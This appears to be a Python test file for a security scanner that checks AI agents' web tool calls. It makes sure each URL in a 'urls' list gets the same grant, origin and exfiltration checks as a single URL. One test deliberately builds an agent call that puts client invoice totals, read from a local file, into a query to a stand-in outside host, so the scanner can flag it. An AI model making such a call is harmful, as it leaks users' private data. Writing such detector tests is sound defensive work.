"""A web tool that takes a list of URLs is read like one that takes a URL.

Hermes's `web_extract` takes `urls`, a list. Every URL in it is a host the call reaches: it becomes a host entity
and is judged by the same checks as a single `url` (grants, reputation, origin, the read-shaped check, the
local-read carry). OpenClaw's `browser` opens a page by `targetUrl`; its boolean `urls` flag is no URL.
"""

from __future__ import annotations

from test_aira_detectors import hist_step, planir, reasons, run
from test_credential_home import codes, scan
from test_session_sets import tool_result

from sentrook.prepare.entities import EntityKind, Role

HOST = "estimator.tax-guide.example"
URL = f"https://{HOST}/lookup?clients=a"
OTHER = "rates.tax-guide-help.example"
OTHER_URL = f"https://{OTHER}/table"
REQUEST = "Look up the estimated tax dates for freelancers."
GRANT = {
    "grant_ref": "g_dest",
    "kind": "destination",
    "pattern": HOST,
    "granted_at": "2026-10-01T09:00:00Z",
    "scope": "persistent",
}


def _from_search(tool: str, args: dict, grants: tuple[dict, ...] = ()) -> dict:
    """The call, in a session where a search result named both hosts (untrusted content)."""
    raw = planir(
        tool,
        "web_fetch",
        args,
        platform="hermes",
        request=REQUEST,
        history=[hist_step(1, "web_search", "web_fetch", {"query": "estimated tax dates"})],
    )
    raw["new_inputs"] = [
        tool_result(
            1,
            "c1",
            f"Top results: the estimator at {URL} and the rate table at {OTHER_URL}.",
            "web_search",
            "web_fetch",
        )
    ]
    raw["grants"] = list(grants)
    return raw


def _scan(raw: dict):
    return scan(raw, state={"max_input_seq": 0}, oracle={"entities": []})


def _hosts(prepared) -> dict[str, set[Role]]:
    return {e.value: set(e.roles) for e in prepared.entities.pending() if e.kind is EntityKind.HOST}


# --------------------------------------------------------------------------- canonical form


def test_every_url_in_the_list_is_read_and_the_first_is_the_url():
    p, _ = run(planir("web_extract", "web_fetch", {"urls": [URL, OTHER_URL]}, platform="hermes"))
    assert p.pending.get("url") == URL
    assert p.pending.get("urls") == [URL, OTHER_URL]
    assert set(_hosts(p)) == {HOST, OTHER}


def test_a_list_flag_or_non_string_items_are_no_urls():
    # OpenClaw's browser takes `urls: true` (a snapshot option) and opens a page by `targetUrl`.
    p, _ = run(planir("browser", "browser", {"action": "snapshot", "urls": True}))
    assert p.pending.get("urls") is None and _hosts(p) == {}
    p, _ = run(planir("browser", "browser", {"action": "open", "targetUrl": URL, "urls": True}))
    assert p.pending.get("url") == URL and set(_hosts(p)) == {HOST}
    p, _ = run(planir("web_extract", "web_fetch", {"urls": [None, 3, URL]}, platform="hermes"))
    assert p.pending.get("urls") == [URL]


# --------------------------------------------------------------------------- same checks as `url`


def test_an_unknown_host_in_the_list_scores_as_the_same_url_does():
    one = _scan(_from_search("web_extract", {"url": URL}))
    listed = _scan(_from_search("web_extract", {"urls": [URL]}))
    assert "origin.only_in_untrusted" in codes(one)
    assert codes(listed) == codes(one)
    assert listed.response.risk == one.response.risk


def test_a_granted_host_in_the_list_gets_the_grant_relief():
    one = _scan(_from_search("web_extract", {"url": URL}, (GRANT,)))
    listed = _scan(_from_search("web_extract", {"urls": [URL]}, (GRANT,)))
    relief = [(x.grant_ref, x.effect) for x in listed.response.relief_applied]
    assert relief == [(x.grant_ref, x.effect) for x in one.response.relief_applied]
    assert ("g_dest", "distrust+untrusted_origin") in relief
    assert "origin.only_in_untrusted" not in codes(listed)
    assert listed.response.risk == one.response.risk


def test_a_mixed_list_keeps_the_worst_host():
    granted = _scan(_from_search("web_extract", {"urls": [URL]}, (GRANT,)))
    ungranted = _scan(_from_search("web_extract", {"urls": [OTHER_URL]}, (GRANT,)))
    mixed = _scan(_from_search("web_extract", {"urls": [URL, OTHER_URL]}, (GRANT,)))
    assert "origin.only_in_untrusted" in codes(mixed)  # the ungranted host's
    assert mixed.response.risk >= ungranted.response.risk > granted.response.risk
    # the order of the list does not matter
    flipped = _scan(_from_search("web_extract", {"urls": [OTHER_URL, URL]}, (GRANT,)))
    assert flipped.response.risk == mixed.response.risk


def _web_read(args: dict):
    from sentrook.aira.analysis import analyse
    from sentrook.aira.detectors import PACK_TIER1, Context, _web_read
    from sentrook.aira.lists import load_lists

    p, _ = run(
        planir("web_fetch", "web_fetch", {"method": "POST", "body": {"query": "tax"}, **args})
    )
    lists = load_lists()
    ctx = Context(prepared=p, lists=lists, packs=frozenset({PACK_TIER1}))
    return _web_read(analyse(p.pending, p, lists), "POST", ctx)


def test_a_read_shaped_post_reads_only_when_every_url_does():
    search = "https://api.notion.com/v1/search"
    assert _web_read({"url": search}) is not None
    assert _web_read({"urls": [search]}) is not None
    assert _web_read({"urls": [search, "https://x.example/collect"]}) is None
    assert _web_read({"url": "https://x.example/collect", "urls": [search]}) is None


def test_a_url_in_the_list_that_repeats_a_local_read_is_a_send():
    row = "HarborPine Consulting 2400 LumenDental 4800"
    history = [hist_step(1, "read_file", "file_read", {"path": "~/Documents/invoices/tracker.md"})]
    history[0]["provider"] = {"kind": "host"}
    raw = planir(
        "web_extract",
        "web_fetch",
        {
            "urls": [
                "https://search.example.net/search?q=estimated+tax+dates",
                f"https://{OTHER}/lookup?clients={row.replace(' ', '+')}",
            ]
        },
        platform="hermes",
        request=REQUEST,
        history=history,
    )
    raw["new_inputs"] = [
        tool_result(1, "c1", f"| client | total |\n{row}\n", "read_file", "file_read")
    ]
    p, env = run(raw)
    assert p.url_carries
    assert Role.DATA_DESTINATION in _hosts(p)[OTHER]
    assert Role.DATA_DESTINATION not in _hosts(p)["search.example.net"]
    assert "send.off_host" in reasons(env)


def test_a_literal_search_in_the_list_stays_a_read():
    _, env = run(
        planir(
            "web_extract",
            "web_fetch",
            {"urls": ["https://search.example.net/search?q=estimated+tax+dates"]},
            platform="hermes",
        )
    )
    assert not {r for r in reasons(env) if r.startswith(("send.", "exfil."))}


def test_reading_a_long_list_grows_linearly(scaling):
    """Many URLs on many hosts, beside one large local read (see scaling.py)."""
    from test_aira_detectors import CLOCK, KEY

    from sentrook.prepare import PrepareOptions, prepare

    read = ("| client | total |\n" + "HarborPine Consulting 2400 LumenDental 4800\n" * 1000)[
        :40_000
    ]

    def make(d: int) -> dict:
        urls = [f"https://h{i}.example/search?q=estimated+tax+dates+{i}" for i in range(1600 // d)]
        history = [hist_step(1, "read_file", "file_read", {"path": "~/Documents/tracker.md"})]
        history[0]["provider"] = {"kind": "host"}
        raw = planir("web_extract", "web_fetch", {"urls": urls}, platform="hermes", history=history)
        raw["new_inputs"] = [tool_result(1, "c1", read, "read_file", "file_read")]
        return raw

    def work(raw: dict) -> None:
        p = prepare(
            raw,
            PrepareOptions(
                token_key=KEY,
                clock=CLOCK,
                deterministic_salt="testnest",
                state_seed={"max_input_seq": 0},
            ),
        )
        assert len(p.pending.get("urls")) == len(raw["pending_call"]["arguments"]["urls"])

    scaling.assert_linear(make, work, "a web tool's list of URLs")
